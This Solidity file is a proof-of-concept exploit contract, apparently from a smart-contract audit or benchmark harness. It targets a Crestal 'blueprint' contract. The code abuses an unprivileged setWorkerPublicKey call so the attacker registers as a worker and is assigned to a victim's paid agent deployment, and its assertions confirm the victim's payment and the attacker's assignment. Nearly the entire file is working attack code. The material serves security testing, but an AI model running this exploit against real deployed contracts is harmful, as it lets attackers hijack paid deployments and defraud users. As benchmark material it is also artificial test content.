// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L06b1_r2 is ExhibitHarness {
    address internal attacker;
    address internal victim;
    uint256 internal cost;

    function _isListed(address who) internal view returns (bool) {
        address[] memory workers = blueprint.getWorkerAddresses();
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == who) return true;
        }
        return false;
    }

    function _doCreate() internal returns (bytes32) {
        bytes32 projectId = keccak256(abi.encodePacked("victim-project", victim, block.timestamp));
        vm.prank(victim);
        return blueprint.createAgentWithToken(
            projectId, "base64Proposal", attacker, "app.crestal.network", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        attacker = vm.addr(0xB0B);
        victim = address(0xCAFE);
        cost = 100 ether;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 workersBefore = blueprint.getWorkerAddresses().length;
        bool bypassOk = _bypass(
            "unprivilegedSetWorkerPublicKey",
            address(blueprint),
            abi.encodeWithSignature("setWorkerPublicKey(bytes)", bytes(hex"deadbeef"))
        );
        assertTrue(bypassOk, "setWorkerPublicKey bypass failed");
        assertGt(blueprint.getWorkerAddresses().length, workersBefore, "worker was not registered");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(bytes(hex"cafebabe"));
        assertTrue(_isListed(attacker), "attacker not listed as worker");

        uint256 victimBalBefore = mockToken.balanceOf(victim);
        uint256 feeWalletBalBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        bytes32 requestID = _doCreate();

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker is not assigned as worker");
        assertEq(victimBalBefore - mockToken.balanceOf(victim), cost, "victim did not lose payment");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()) - feeWalletBalBefore,
            cost,
            "fee wallet did not receive payment"
        );
    }
}

